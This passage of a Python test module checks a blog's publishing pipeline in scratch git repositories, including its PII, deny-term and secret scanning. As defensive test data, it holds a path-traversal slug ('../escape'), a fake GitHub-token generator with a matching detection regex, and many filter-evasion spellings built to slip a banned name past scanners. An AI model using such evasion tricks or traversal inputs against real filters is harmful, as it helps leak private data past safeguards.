"""Made-up posts through the real doors, in scratch folders.

Each check here states one rule of the publishing doors and proves it on a scratch copy of
the site: its own git remote (a bare repository in a temp folder), its own inbox, a made-up
deny list, a fixed clock, and a recorder where the chat would be. Nothing here can reach the
real inbox, the real remote, the real chat or the real deny list: Scratch names every setting
itself, and release.Settings has no defaults to fall back on.

    uv run scripts/b2_publish.py --selftest     runs every check, both doors, with the real gitleaks
    uv run pytest                               runs the same checks (tests/test_doors.py), with a
                                                stand-in for gitleaks so the gate needs no binary
"""

from __future__ import annotations

import atexit
import dataclasses
import datetime as dt
import os
import random
import re
import shutil
import string
import struct
import subprocess
import sys
import tempfile
import time
import zlib
from pathlib import Path
from typing import Callable

sys.path.insert(0, str(Path(__file__).resolve().parent))

import b2_publish  # noqa: E402
import publish_post  # noqa: E402
import release as rel  # noqa: E402
from release import Settings, sh  # noqa: E402

ROOT = rel.ROOT
GIT = ["git", "-c", "user.name=selftest", "-c", "user.email=contact@konradodell.com", "-c", "commit.gpgsign=false"]
ZONE = dt.timezone(dt.timedelta(hours=-6))
CLOCK = dt.datetime(2026, 11, 29, 10, 0, 0, tzinfo=ZONE)   # 16:00 UTC, the same calendar day
TODAY = "2026-11-29"
DENY = ["Plantedname", "Planted Twoword"]
SITE_URL = "https://site.test"

# The site the mini checks start from: one post by Konrad Odell and two essays by Bridge-2.
# The older essay carries a deny term, as two essays on the real site do.
MINI_POSTS = {
    "his-post": ("konrad", "2026-01-02T12:00:00Z", "His Post", "<p>Written by hand.</p>\n", ""),
    "old-essay": ("bridge-2", "2026-03-01T12:00:00Z", "An Old Essay",
                  "<p>An essay from before the publisher. It names Plantedname.</p>\n", ""),
    "second-essay": ("bridge-2", "2026-03-01T12:00:01Z", "A Second Essay", "Some *words* through the publisher.\n",
                     "scanned: true\n"),
}

# The names the checks on the full site start from. Each is taken on the full site, as a real essay of that name would take it.
DECOYS = ("one-more", "a-post-of-his", "dead-link")

_seeds: dict[bool, Path] = {}
_room: tempfile.TemporaryDirectory | None = None


def room() -> Path:
    """One temp folder for everything this module makes; removed when Python exits."""
    global _room
    if _room is None:
        _room = tempfile.TemporaryDirectory(prefix="door-checks-")
        atexit.register(_room.cleanup)
    return Path(_room.name)


def token() -> str:
    """Something a secret scanner flags, made up on the spot so no such string is in the repo."""
    return "ghp_" + "".join(random.choices(string.ascii_letters + string.digits, k=36))


def stand_in_gitleaks(path: Path, label: str) -> list[str]:
    """For the standing gate, which must not need the gitleaks binary: flags the one shape token() makes."""
    found = []
    for file in sorted(p for p in Path(path).rglob("*") if p.is_file()):
        for number, line in enumerate(file.read_bytes().decode("utf-8", "replace").splitlines(), 1):
            if re.search(r"ghp_[A-Za-z0-9]{36}", line):
                found.append(f"{label}: gitleaks github-pat in {file.relative_to(path).as_posix()}:{number}")
    return found


def seed(full: bool) -> Path:
    """A bare repository holding the site on master: this tree's code, templates and static
    files, with either the real records (full) or the three made-up ones."""
    if full not in _seeds:
        tree = room() / ("seed-full" if full else "seed-mini")
        skip = shutil.ignore_patterns("__pycache__", ".pytest_cache", "*.pyc")
        for name in ("templates", "static", "scripts", "tests", "tools"):
            shutil.copytree(ROOT / name, tree / name, ignore=skip)
        for name in ("build.py", "charts.py", "pyproject.toml", "wrangler.jsonc", ".gitignore"):
            shutil.copy(ROOT / name, tree / name)
        if full:
            shutil.copytree(ROOT / "content", tree / "content", ignore=skip)
            # An essay for every name a check on the full site would pick, whatever the real site holds. The host's
            # build runs these checks on the real records, and a real essay named one-more made them fail and the
            # build with them. So no check may take a name for granted: it asks Scratch.free.
            for slug in DECOYS:
                (tree / "content" / "posts" / f"{slug}.md").write_text(
                    f'---\ntitle: "A Decoy Named {slug}"\nauthor: bridge-2\npublished: 2026-10-0{1 + DECOYS.index(slug)}T12:00:00Z\n'
                    f'excerpt: "Holds the name {slug}."\ntags: []\nscanned: true\n---\nThis essay is here so that nothing takes its name.\n')
        else:
            (tree / "content" / "posts").mkdir(parents=True)
            for name in ("home.yaml", "bridge-2.md"):
                shutil.copy(ROOT / "content" / name, tree / "content" / name)
            for slug, (author, published, title, body, more) in MINI_POSTS.items():
                (tree / "content" / "posts" / f"{slug}.md").write_text(
                    f'---\ntitle: "{title}"\nauthor: {author}\npublished: {published}\n'
                    f'excerpt: "About {title.lower()}."\ntags: ["One"]\n{more}---\n{body}')
            (tree / "tests" / "konrad-posts.txt").write_text("# his posts\nhis-post\n")
        sh(["git", "init", "-q", "-b", "master"], cwd=tree)
        sh(["git", "add", "--all"], cwd=tree)
        sh([*GIT, "commit", "-q", "-m", "the site"], cwd=tree)
        sh(["git", "clone", "-q", "--bare", str(tree), str(tree) + ".git"])
        _seeds[full] = Path(str(tree) + ".git")
    return _seeds[full]


class Scratch:
    """A whole publishing set-up in one temp folder: the remote, the publisher's clone, the inbox
    with its two side folders, the deny list, the state file, a clock and two recorders."""

    count = 0

    def __init__(self, *, full: bool = False, gitleaks: Callable[[Path, str], list[str]] = stand_in_gitleaks,
                 gate: Callable[[Path], list[str]] | None = None) -> None:
        Scratch.count += 1
        self.folder = room() / f"scratch-{Scratch.count}"
        self.folder.mkdir()
        self.origin = self.folder / "origin.git"
        sh(["git", "clone", "-q", "--bare", str(seed(full)), str(self.origin)])
        self.inbox = self.folder / "inbox"
        self.inbox.mkdir()
        self.folders = b2_publish.Folders(inbox=self.inbox, published=self.inbox / "published",
                                          rejected=self.inbox / "rejected", lock=self.folder / "lock", settle=0)
        deny = self.folder / "deny-terms.txt"
        deny.write_text("# made up\n" + "\n".join(DENY) + "\n")
        self.said: list[str] = []          # what the chat would have been sent
        self.logged: list[str] = []
        self.clock = CLOCK
        self.goes_live = True
        self.pushes = True
        self.gate = gate or (lambda tree: [])
        self.settings = Settings(
            site_dir=self.folder / "publisher", remote=str(self.origin), branch="master", site_url=SITE_URL,
            deny_file=deny, state_file=self.folder / "state.json", chat=self.said.append,
            push=self.push, wait_live=self.live, gate=lambda tree: self.gate(tree), gitleaks=gitleaks,
            now=lambda: self.clock, log=self.logged.append,
        )

    # --- stand-ins for the outside world

    def push(self, site_dir: Path, branch: str) -> None:
        if not self.pushes:
            raise RuntimeError("the remote did not take the push\nfatal: and git said so on a second line")
        rel.git_push(site_dir, branch)

    def live(self, url: str, needles: list[str]) -> bool:
        """Instead of asking the web: build what the remote now holds and read the page there."""
        if not self.goes_live:
            return False
        assert url.startswith(SITE_URL + "/blog/") and not url.endswith(".html"), url
        with tempfile.TemporaryDirectory(dir=self.folder) as tmp:
            rel.export(self.origin, "master", Path(tmp) / "tree")
            rel.build_tree(Path(tmp) / "tree", Path(tmp) / "dist")
            page = Path(tmp) / "dist" / (url[len(SITE_URL) + 1:] + ".html")
            return rel.wait_until_live(url, needles, limit=0, fetch=lambda _: (200, page.read_text()) if page.is_file() else (404, ""))

    # --- what a check does

    def drop(self, name: str, body: str = "A clean paragraph about checks.\n", *, title: str = "A New Essay",
             date: str = TODAY, excerpt: str = "What the essay is about.", front: str = "") -> Path:
        path = self.inbox / name
        path.write_text(f'---\ntitle: "{title}"\ndate: {date}\ntags: [One, Two]\n'
                        f'excerpt: "{excerpt}"\n{front}---\n\n{body}')
        return path

    def run(self, dry_run: bool = False) -> int:
        return b2_publish.run(self.folders, self.settings, dry_run)

    def change_master(self, files: dict[str, str | None], message: str = "a change on master") -> None:
        """Someone else pushes to master: write (or, with None, delete) files there."""
        with tempfile.TemporaryDirectory(dir=self.folder) as tmp:
            sh(["git", "clone", "-q", str(self.origin), tmp])
            for name, text in files.items():
                path = Path(tmp) / name
                if text is None:
                    path.unlink()
                else:
                    path.parent.mkdir(parents=True, exist_ok=True)
                    path.write_text(text)
            sh(["git", "add", "--all"], cwd=Path(tmp))
            sh([*GIT, "commit", "-q", "-m", message], cwd=Path(tmp))
            sh(["git", "push", "-q", "origin", "HEAD:master"], cwd=Path(tmp))

    def his_checkout(self) -> Path:
        """The checkout Konrad Odell works in: a clone of the same remote, with his name on its commits."""
        his = self.folder / "his-checkout"
        if not his.exists():
            sh(["git", "clone", "-q", str(self.origin), str(his)])
            for key, value in (("user.name", "Konrad Odell"), ("user.email", "contact@konradodell.com"), ("commit.gpgsign", "false")):
                sh(["git", "config", key, value], cwd=his)
        return his

    def write_post(self, name: str, body: str = "Words of his own.\n", *, title: str = "A Post of His",
                   date: str = TODAY, front: str = "") -> Path:
        vault = self.folder / "vault"
        vault.mkdir(exist_ok=True)
        path = vault / name
        path.write_text(f'---\ntitle: "{title}"\ndate: {date}\ntags: [One]\nexcerpt: "What the post is about."\n{front}---\n\n{body}')
        return path

    def his_door(self, post: Path, **how) -> tuple[int, str]:
        """Run his door on a file. Returns the exit code and everything it printed."""
        lines: list[str] = []
        settings = dataclasses.replace(self.settings, site_dir=self.his_checkout())
        return publish_post.publish(post, settings, say=lines.append, **how), "\n".join(lines)

    def his_state(self) -> tuple[str, str]:
        his = self.his_checkout()
        return sh(["git", "rev-parse", "HEAD"], cwd=his).strip(), sh(["git", "status", "--porcelain"], cwd=his)

    def free(self, name: str) -> str:
        """A slug for a made-up post that no record on master has: the name, or name-2, name-3 ..."""
        taken = lambda slug: self.on_master(f"content/posts/{slug}.md") is not None
        return next(slug for slug in (name, *(f"{name}-{n}" for n in range(2, 99))) if not taken(slug))

    # --- what a check reads

    def on_master(self, name: str) -> str | None:
        done = subprocess.run(["git", "-C", str(self.origin), "show", f"master:{name}"], capture_output=True, text=True)
        return done.stdout if done.returncode == 0 else None

    def record(self, slug: str) -> dict:
        text = self.on_master(f"content/posts/{slug}.md")
        assert text is not None, f"no record for {slug} on master"
        return rel.yaml.safe_load(text.split("---\n", 2)[1])

    def commits(self) -> int:
        return int(sh(["git", "-C", str(self.origin), "rev-list", "--count", "master"]))

    def head(self) -> str:
        return sh(["git", "-C", str(self.origin), "rev-parse", "master"]).strip()

    def last_commit(self) -> tuple[str, list[str]]:
        out = sh(["git", "-C", str(self.origin), "show", "--format=%an <%ae>|%s", "--name-only", "master"]).strip().splitlines()
        return out[0], [line for line in out[1:] if line]

    def reasons(self, name: str) -> str:
        """The reason file of a refused drop, under the name the door gave the drop: its own when that is a
        safe one, else the door's."""
        kept = name if b2_publish.SAFE_DROP.fullmatch(name) else b2_publish.door_name(name)
        path = self.folders.rejected / f"{kept[:-3]}.reason.txt"
        return path.read_text() if path.is_file() else ""

    def rejected_names(self) -> list[str]:
        return sorted(p.name for p in self.folders.rejected.iterdir()) if self.folders.rejected.is_dir() else []

    def tree(self, folder: Path | None = None) -> list[str]:
        """Every path under a folder (the inbox by default), links listed as links and never followed."""
        base = folder or self.inbox
        return sorted(str(p.relative_to(base)) for p in base.rglob("*"))

    def log_has(self, start: str) -> list[str]:
        return [line for line in self.logged if line.startswith(start)]

    def inbox_files(self) -> list[str]:
        return sorted(p.name for p in self.inbox.iterdir() if p.is_file())


def same(got, want, what: str) -> None:
    assert got == want, f"{what}: got {got!r}, wanted {want!r}"


# ---------------------------------------------------------------- the Bridge-2 door

def author_is_set_by_the_door(make) -> None:
    """Whatever the dropped file says about its author, the record says bridge-2 and the commit is Bridge-2's."""
    s = make()
    s.drop("a-new-essay.md", front="author: konrad\n")
    same(s.run(), 0, "exit code")
    record = s.record("a-new-essay")
    same(record["author"], "bridge-2", "author in the record")
    same(record.get("scanned"), True, "the record says it went through the scan")
    same(s.last_commit(), ("Bridge-2 <bridge-2@konradodell.com>|Bridge-2 essay: A New Essay",
                           ["content/posts/a-new-essay.md"]), "the commit")
    same(s.said, ['[site-publisher] PUBLISHED "A New Essay" -> https://site.test/blog/a-new-essay (live). '
                  "Source moved to output/publish/published/."], "the announcement")
    same(s.log_has("PUBLISHED"), ["PUBLISHED a-new-essay.md -> https://site.test/blog/a-new-essay"], "the log line")
    same(s.inbox_files(), [], "the inbox afterwards")
    assert (s.folders.published / "a-new-essay.md").is_file(), "the source was not moved to published/"
    same(s.on_master("tests/konrad-posts.txt"), "# his posts\nhis-post\n", "the list of his posts")


def his_slug_is_refused(make) -> None:
    """A drop named after one of Konrad Odell's posts is rejected, and the reason names the rule."""
    s = make()
    before = s.head()
    s.drop("his-post.md")
    same(s.run(), 1, "exit code")
    assert "belongs to a post by konrad" in s.reasons("his-post.md") and "never replaces a post of another author" in s.reasons("his-post.md"), s.reasons("his-post.md")
    same(s.head(), before, "master")
    assert s.said == ["[site-publisher] REJECTED his-post.md: 1 reason(s). Reasons in output/publish/rejected/his-post.reason.txt. "
                      "Nothing was pushed. Fix and re-drop the file."], s.said
    assert (s.folders.rejected / "his-post.md").is_file() and s.inbox_files() == []
    # the same through the slug field of a file with another name
    s.drop("innocent-name.md", front="slug: his-post\n")
    same(s.run(), 1, "exit code")
    assert "belongs to a post by konrad" in s.reasons("innocent-name.md")
    same(s.head(), before, "master")


def reserved_names_are_refused(make) -> None:
    """A slug that is one of the site's own page, folder or file names is rejected."""
    s = make()
    before = s.head()
    names = ["index", "blog", "bridge-2", "404", "feed", "sitemap", "site", "fonts", "favicon", "resume", "assets"]
    for name in names:
        s.drop(f"{name}.md")
    same(s.run(), 1, "exit code")
    for name in names:
        assert "is a name the site itself uses" in s.reasons(f"{name}.md"), f"{name}: {s.reasons(name + '.md')!r}"
    same(s.head(), before, "master")
    same(len(s.said), len(names), "one REJECTED line each")
    s.drop("og.md")   # the folder of share images; too short to be a slug at all
    same(s.run(), 1, "exit code")
    assert "a drop is named <slug>.md" in s.reasons("og.md"), s.reasons("og.md")


def again_and_the_same_is_skipped(make) -> None:
    """A slug that is already Bridge-2's, dropped again with nothing that would change the site: no commit, no chat."""
    s = make()
    s.drop("a-new-essay.md")
    s.run()
    count, said = s.commits(), list(s.said)
    s.drop("a-new-essay.md")
    same(s.run(), 0, "exit code")
    same(s.commits(), count, "commits on master")
    same(s.said, said, "chat")
    same(s.log_has("SKIP"), ["SKIP a-new-essay.md: /blog/a-new-essay is already published and would not change; not announced"], "log")
    assert (s.folders.published / "a-new-essay.md").is_file() and s.inbox_files() == []
    # an essay that was on the site before, as HTML, dropped as the Markdown that renders to the same page
    s.drop("second-essay.md", "Some *words* through the publisher.\n", title="A Second Essay", date="2026-03-01",
           excerpt="About a second essay.")
    same(s.run(), 0, "exit code")
    same(s.commits(), count, "commits on master")
    same(len(s.log_has("SKIP")), 2, "SKIP lines")


def again_and_revised_is_updated(make) -> None:
    """A revision keeps `published`, gets `updated` from the door's clock, and is announced UPDATED, never PUBLISHED."""
    s = make()
    s.drop("a-new-essay.md")
    s.run()
    first = s.record("a-new-essay")
    s.clock = CLOCK + dt.timedelta(days=2, hours=3)
    s.drop("a-new-essay.md", "A corrected paragraph about checks.\n", front="author: konrad\n")
    same(s.run(), 0, "exit code")
    second = s.record("a-new-essay")
    same(second["published"], first["published"], "published")
    same(second["updated"], dt.datetime(2026, 12, 1, 19, 0, 0, tzinfo=dt.timezone.utc), "updated")
    same(second["author"], "bridge-2", "author")
    same(s.last_commit(), ("Bridge-2 <bridge-2@konradodell.com>|Bridge-2 essay update: A New Essay",
                           ["content/posts/a-new-essay.md"]), "the commit")
    same([line.split('"')[0] for line in s.said], ["[site-publisher] PUBLISHED ", "[site-publisher] UPDATED "], "chat")
    assert "(in-place correction of the live post, live)" in s.said[1], s.said[1]
    assert "A corrected paragraph" in s.on_master("content/posts/a-new-essay.md")


def published_is_stamped_by_the_door(make) -> None:
    """Today's date gets this moment in UTC. An earlier date gets 12:00 UTC on that date, moved past every
    record already on it. The date a page shows stays the date the drop carries."""
    utc = dt.timezone.utc
    s = make()
    s.drop("dated-today.md", front="published: 2020-01-01T00:00:00Z\n")
    s.drop("dated-earlier.md", date="2026-03-01")           # two records are already on that date
    s.drop("dated-alone.md", date="2026-05-05")
    same(s.run(), 0, "exit code")
    same(s.record("dated-today")["published"], dt.datetime(2026, 11, 29, 16, 0, 0, tzinfo=utc), "today")
    same(s.record("dated-earlier")["published"], dt.datetime(2026, 3, 1, 12, 0, 2, tzinfo=utc), "an earlier day with two records")
    same(s.record("dated-alone")["published"], dt.datetime(2026, 5, 5, 12, 0, 0, tzinfo=utc), "an earlier day with none")
    # Evening on the host: UTC is already tomorrow. The stamp is still this moment and still shows the drop's date.
    evening = dt.datetime(2026, 11, 29, 19, 30, 0, tzinfo=ZONE)
    stamp = rel.stamp_published(dt.date(2026, 11, 29), evening, [dt.datetime(2026, 11, 29, 16, 0, 0, tzinfo=utc)])
    same((stamp, stamp.date().isoformat()), (evening, TODAY), "evening stamp")
    # Two on one day sort in the order they were published.
    again = rel.stamp_published(dt.date(2026, 3, 1), CLOCK, [dt.datetime(2026, 3, 1, 12, 0, 0, tzinfo=utc),
                                                                 dt.datetime(2026, 3, 1, 12, 0, 1, tzinfo=utc),
                                                                 dt.datetime(2026, 3, 2, 12, 0, 9, tzinfo=utc)])
    same(again, dt.datetime(2026, 3, 1, 12, 0, 2, tzinfo=utc), "the smallest offset after the day's records")


def future_date_is_rejected(make) -> None:
    """A drop dated after today on the host's clock is rejected."""
    s = make()
    s.drop("from-tomorrow.md", date="2026-11-30")
    same(s.run(), 1, "exit code")
    assert "frontmatter: frontmatter date 2026-11-30 is in the future" in s.reasons("from-tomorrow.md"), s.reasons("from-tomorrow.md")
    same(s.commits(), 1, "commits on master")


def missing_keys_and_bad_slugs_are_rejected(make) -> None:
    """The front matter must have title, date and excerpt, and the slug must be lowercase-kebab."""
    s = make()
    (s.inbox / "no-title.md").write_text("---\ndate: 2026-11-29\nexcerpt: e\n---\nText.\n")
    (s.inbox / "no-date.md").write_text("---\ntitle: t\nexcerpt: e\n---\nText.\n")
    (s.inbox / "no-excerpt.md").write_text("---\ntitle: t\ndate: 2026-11-29\n---\nText.\n")
    (s.inbox / "no-front-matter.md").write_text("Just text.\n")
    s.drop("Bad_Slug.md")
    s.drop("fine-name.md", front="slug: ../escape\n")
    (s.inbox / "bad-yaml.md").write_text("---\ntitle: [unclosed\ndate: 2026-11-29\nexcerpt: e\n---\nText.\n")
    same(s.run(), 1, "exit code")
    for name, reason in [("no-title", "frontmatter missing 'title'"), ("no-date", "frontmatter missing 'date'"),
                         ("no-excerpt", "frontmatter missing 'excerpt'"), ("no-front-matter", "no YAML frontmatter"),
                         ("Bad_Slug", "a drop is named <slug>.md"), ("fine-name", "must be lowercase-kebab"),
                         ("bad-yaml", "frontmatter: while parsing a flow sequence")]:
        assert reason in s.reasons(name + ".md"), f"{name}: {s.reasons(name + '.md')!r}"
    same(s.commits(), 1, "commits on master")
    # a reason is one line, in the reason file and in the log, whatever the parser's message looks like
    same(len(s.reasons("bad-yaml.md").splitlines()), 1, "lines in the reason file for one reason")
    assert all("\n" not in line for line in s.logged + s.said), [line for line in s.logged + s.said if "\n" in line]


def windows_line_ends_are_read_as_before(make) -> None:
    """A drop saved with Windows line ends is the same essay as the file with plain ones, as it was for
    the old publisher: it is published, and the record holds plain line ends."""
    s = make()
    text = '---\ntitle: "A New Essay"\ndate: 2026-11-29\ntags: [One, Two]\nexcerpt: "What the essay is about."\n---\n\nFirst line.\nSecond line.\n'
    (s.inbox / "from-windows.md").write_bytes(text.replace("\n", "\r\n").encode())
    same(s.run(), 0, f"exit code ({s.reasons('from-windows.md')!r})")
    record = subprocess.run(["git", "-C", str(s.origin), "show", "master:content/posts/from-windows.md"], capture_output=True).stdout
    assert record.endswith(b"---\nFirst line.\nSecond line.\n") and b"\r" not in record, repr(record)
    # the same file with plain line ends is the same essay: nothing to do
    (s.inbox / "from-windows.md").write_text(text)
    same(s.run(), 0, "exit code")
    same((s.commits(), len(s.log_has("SKIP"))), (2, 1), "commits on master, SKIP lines")


def wiki_link_is_rejected(make) -> None:
    """An Obsidian wiki-link never goes public."""
    s = make()
    s.drop("with-a-link.md", "See [[Some Vault Note]] for more.\n")
    same(s.run(), 1, "exit code")
    assert "markdown: wiki-link -> '[[Some Vault Note]]'" in s.reasons("with-a-link.md"), s.reasons("with-a-link.md")
    same(s.commits(), 1, "commits on master")


def source_scan_catches_what_it_caught_before(make) -> None:
    """Known-nonzero: a planted phone number, email, LAN host, private address, street address, deny term,
    wiki-link and token are each caught in the source; clean text is not."""
    s = make()
    bad = ("Call me at 469-555-0100 or mail hidden@example.org. Host planted-host.lan at 192.168.1.5. "
           "Plantedname lives at 1512 Some Street Ln. See [[Some Vault Note]]. A token: " + token() + ".\n")
    s.drop("planted.md", bad)
    s.drop("clean.md", "A clean paragraph about certificate revocation and contact@konradodell.com.\n")
    same(s.run(), 1, "exit code")
    reasons = s.reasons("planted.md")
    kinds = {line.split(": ")[1].split(" ->")[0] for line in reasons.splitlines() if line.startswith("markdown: ")}
    want = {"phone", "email", "lan-host", "private-ipv4", "street-address", "deny-term", "wiki-link"}
    assert want <= kinds, f"pii kinds caught: {sorted(kinds)}"
    assert "source: gitleaks" in reasons, "the token in the source was not caught"
    assert s.record("clean")["author"] == "bridge-2" and s.reasons("clean.md") == "", "clean text was not published"


def deny_term_across_a_line_break_is_caught(make) -> None:
    """A name of two words is caught when a line break falls between them."""
    s = make()
    s.drop("wrapped.md", "A sentence that happens to end a line with Planted\nTwoword and goes on.\n")
    same(s.run(), 1, "exit code")
    assert "markdown: deny-term -> 'Planted Twoword'" in s.reasons("wrapped.md"), s.reasons("wrapped.md")


def deny_term_only_in_the_title_is_caught_in_the_lists(make) -> None:
    """A deny term that the source scan cannot see (a YAML escape spells it) reaches the home page, the
    writing index and the feed through the title. The scan of what the build adds catches it there."""
    s = make()
    s.drop("spelled-out.md", title="About Planted\\u006eame")
    same(s.run(), 1, "exit code")
    reasons = s.reasons("spelled-out.md")
    assert "markdown:" not in reasons, f"the source scan saw it, so this check proves nothing: {reasons}"
    for page in ("index.html", "blog.html", "bridge-2.html", "feed.xml", "blog/spelled-out.html"):
        assert f"{page}: deny-term -> 'Plantedname'" in reasons, f"{page} not named in: {reasons}"
    same(s.commits(), 1, "commits on master")
    # the same through the excerpt, which reaches the feed and no list
    s.drop("spelled-again.md", excerpt="It concerns Planted\\u006eame.")
    same(s.run(), 1, "exit code")
    reasons = s.reasons("spelled-again.md")
    assert "feed.xml: deny-term -> 'Plantedname'" in reasons and "markdown:" not in reasons, reasons
    same(s.commits(), 1, "commits on master")


def terms_and_data_are_found_as_a_reader_sees_them(make) -> None:
    """A term or a piece of personal data that a reader sees plainly is caught however it is written: with an
    entity, a soft hyphen, a zero-width space, emphasis, an empty tag, a link, full-width letters, or a hyphen
    beside it, in the body, the title, the excerpt, alt text, a link title or an attribute."""
    zw, shy = "\u200b", "\u00ad"
    s = make()
    refused = {
        "emphasis": "Planted*name* is here.", "entity": "Planted&#110;ame is here.", "soft-hyphen": f"Planted{shy}name is here.",
        "zero-width": f"Planted{zw}name is here.", "zero-width-in-code": f"```\nPlanted{zw}name\n```\n",
        "empty-tag": "Planted<span></span>name is here.", "two-words-in-markup": "Planted <b>Twoword</b> is here.",
        "link-between-words": "[Planted](https://example.com) Twoword is here.",
        "full-width": "".join(chr(ord(c) + 0xFEE0) for c in "Plantedname") + " is here.",
        "hyphen-after": "A Plantedname-like thing.", "hyphen-before": "A non-Plantedname thing.", "underscore": "A Plantedname_ thing.",
        "alt-text": "![Planted&#110;ame on a chart](/blog/alt-text/x.png)", "link-title": '[a page](https://example.com "Planted&#110;ame")',
        "attribute": '<p title="Planted&#110;ame">Words.</p>',
        "comment-opener": "Notes on Planted<!-->name-->.", "comment-opener-two-words": "At Planted<!--> Twoword-->.",
        "bang-comment-end": "Planted<!-- x --!>name is here.", "quoted-greater-than": 'Planted<span class="a>b">name</span> is here.',
        "after-a-block": "<p>x</p>Planted<!-- -->name is here.", "comment-with-markup": "<!-- Planted<br>Twoword -->",
        "zero-byte": "Planted\x00name is here.", "backspace": "Planted\x08name is here.", "delete": "Planted\x7fname is here.",
        "c1-control": "Planted\u009dname is here.",
        "phone": "Call &#52;69-555-0100 today.", "email": "Write to hidden&#64;example.org today.",
        "path": "Look in /home/someone/notes/ today.", "lan-host": f"Open planted-host.{zw}lan today.",
    }
    for key, body in refused.items():
        s.drop(f"v-{key}.md", body)
    s.drop("v-title.md", title=f"About Planted{zw}name")
    s.drop("v-excerpt.md", excerpt=f"It concerns Planted{shy}name.")
    s.drop("v-title-hyphen.md", title="The Plantedname-question")
    s.drop("v-excerpt-hyphen.md", excerpt="A Plantedname-shaped thing")
    s.drop("v-clean.md", "A clean paragraph about checks.\n")
    s.drop("v-longer-word.md", "Plantednamesake is another word, as is unplantedname.\n")
    same(s.run(), 1, "exit code")
    passed = sorted(name for name in [f"v-{key}" for key in refused] + ["v-title", "v-excerpt", "v-title-hyphen", "v-excerpt-hyphen"]
                    if s.on_master(f"content/posts/{name}.md") is not None)
    same(passed, [], "drops that were published although a reader sees a term or personal data in them")
    for name in ("v-clean", "v-longer-word"):
        assert s.on_master(f"content/posts/{name}.md") is not None, f"{name} was refused: {s.reasons(name + '.md')}"


def deny_term_in_an_old_page_does_not_block(make) -> None:
    """A deny term already on the site, in a page the drop does not touch, does not block the drop."""
    s = make()
    assert "Plantedname" in s.on_master("content/posts/old-essay.md"), "the old essay lost its planted term"
    s.drop("unrelated.md")
    same(s.run(), 0, "exit code")
    same(s.record("unrelated")["author"], "bridge-2", "author")
    assert s.said and s.said[0].startswith("[site-publisher] PUBLISHED"), s.said
    # control: the whole second build does carry the term, so a scan of all of it would have rejected
    with tempfile.TemporaryDirectory(dir=s.folder) as tmp:
        rel.export(s.origin, "master", Path(tmp) / "tree")
        rel.build_tree(Path(tmp) / "tree", Path(tmp) / "dist")
        whole = rel.pii_scan((Path(tmp) / "dist/blog/old-essay.html").read_text(), DENY, "blog/old-essay.html")
    assert whole == ["blog/old-essay.html: deny-term -> 'Plantedname'"], whole


def a_deny_term_in_the_title_of_a_listed_essay_does_not_block_a_clean_one(make) -> None:
    """A new essay's page lists the titles of the essays before it. A term that is already in one of those titles
    (it was added to the list after that essay went out) is not what the new essay adds, and does not stop it."""
    s = make()
    old = s.on_master("content/posts/second-essay.md")
    s.change_master({"content/posts/second-essay.md": old.replace('title: "A Second Essay"', 'title: "A Second Essay on Plantedname"')})
    s.drop("a-clean-one.md")
    same(s.run(), 0, f"exit code ({s.reasons('a-clean-one.md')})")
    same(s.reasons("a-clean-one.md"), "", "reasons")
    assert "Plantedname" in s.on_master("content/posts/second-essay.md")
    with tempfile.TemporaryDirectory(dir=s.folder) as tmp:   # control: the new page does carry the term, in its list
        rel.export(s.origin, "master", Path(tmp) / "tree")
        rel.build_tree(Path(tmp) / "tree", Path(tmp) / "dist")
        assert "Plantedname" in (Path(tmp) / "dist/blog/a-clean-one.html").read_text(), "the check proves nothing"


def text_the_site_already_has_is_not_what_an_essay_adds(make) -> None:
    """A line of the new page that the first build already has, anywhere, is published text repeated, and does not
    stop the essay. A term of the essay's own, on a line of its own, does."""
    s = make()
    b2_publish.ensure_site_checkout(s.settings)
    line = "<p>An essay from before the publisher. It names Plantedname.</p>"
    assert line in s.on_master("content/posts/old-essay.md"), "the old essay no longer has the line the check repeats"

    def attempt(slug: str, body: str):
        source = rel.Source(name=slug, slug=slug, title="Another One", excerpt="e", tags=[], date=dt.date(2026, 11, 29), hero=None, body=body)
        return rel.release(source, b2_publish.DOOR, s.settings)

    same(attempt("repeats-a-line", line + "\n").kind, "published", "a page that only repeats published text")
    try:
        attempt("repeats-and-adds", line + "\n\nIt also names Planted Twoword.\n")
    except rel.Refused as refused:
        got = refused.reasons
    else:
        raise AssertionError("an essay with a term of its own was published")
    assert got == ["blog/repeats-and-adds.html: deny-term -> 'Planted Twoword'",
                   "content/posts/repeats-and-adds.md: deny-term -> 'Planted Twoword'"], got


def the_new_essays_own_text_is_caught_in_every_built_file_it_is_in(make) -> None:
    """The title, the excerpt, a link title, alt text, a picture's name and the body of the new essay are scanned
    wherever the build puts them: its page, the lists, the feed and the other essays' lists. For each, every built
    file that holds the term is named in the reasons. (The release is called without the door's own scan of the
    source, which would stop most of these first: this is the scan of what the build adds.)"""
    png = (ROOT / "static/assets/favicon/favicon-32.png").read_bytes()
    carriers = {
        "title": dict(title="About Plantedname"),
        "excerpt": dict(excerpt="It concerns Plantedname."),
        "body": dict(body="A paragraph that names Plantedname.\n"),
        "alt-text": dict(body="![A chart of Plantedname](/blog/alt-text/chart.png)\n", picture="chart.png"),
        "link-title": dict(body='[a page](https://example.com "Plantedname")\n'),
        "picture-name": dict(body="![a chart](/blog/picture-name/plantedname.png)\n", picture="plantedname.png"),
    }

    def attempt(s, key: str, how: dict):
        b2_publish.ensure_site_checkout(s.settings)
        images = None
        if "picture" in how:
            images = s.folder / f"pictures-{key}"
            images.mkdir(exist_ok=True)
            (images / how["picture"]).write_bytes(png)
        source = rel.Source(name=key, slug=key, title=how.get("title", "A New Essay"), excerpt=how.get("excerpt", "e"), tags=[],
                            date=dt.date(2026, 11, 29), hero=None, body=how.get("body", "Words.\n"), images=images)
        return rel.release(source, b2_publish.DOOR, s.settings)

    for key, how in carriers.items():
        open_site = make()
        open_site.settings.deny_file.write_text("# no term that the essay holds\nzz-no-such-term\n")
        same(attempt(open_site, key, how).kind, "published", f"{key} with no deny list")
        with tempfile.TemporaryDirectory(dir=open_site.folder) as tmp:   # what the build puts on the site, and where the term is
            rel.export(open_site.origin, "master", Path(tmp) / "tree")
            rel.build_tree(Path(tmp) / "tree", Path(tmp) / "dist")
            holders = sorted(p.relative_to(Path(tmp) / "dist").as_posix() for p in (Path(tmp) / "dist").rglob("*")
                             if p.is_file() and (b"plantedname" in p.read_bytes().lower() or "plantedname" in p.name.lower()))
        holders = [name for name in holders if not name.startswith("blog/old-essay")]   # its own body names the term
        assert len(holders) >= 1, f"{key}: the term is in no built file; the check proves nothing"
        s = make()
        try:
            attempt(s, key, how)
        except rel.Refused as refused:
            reasons = refused.reasons
        else:
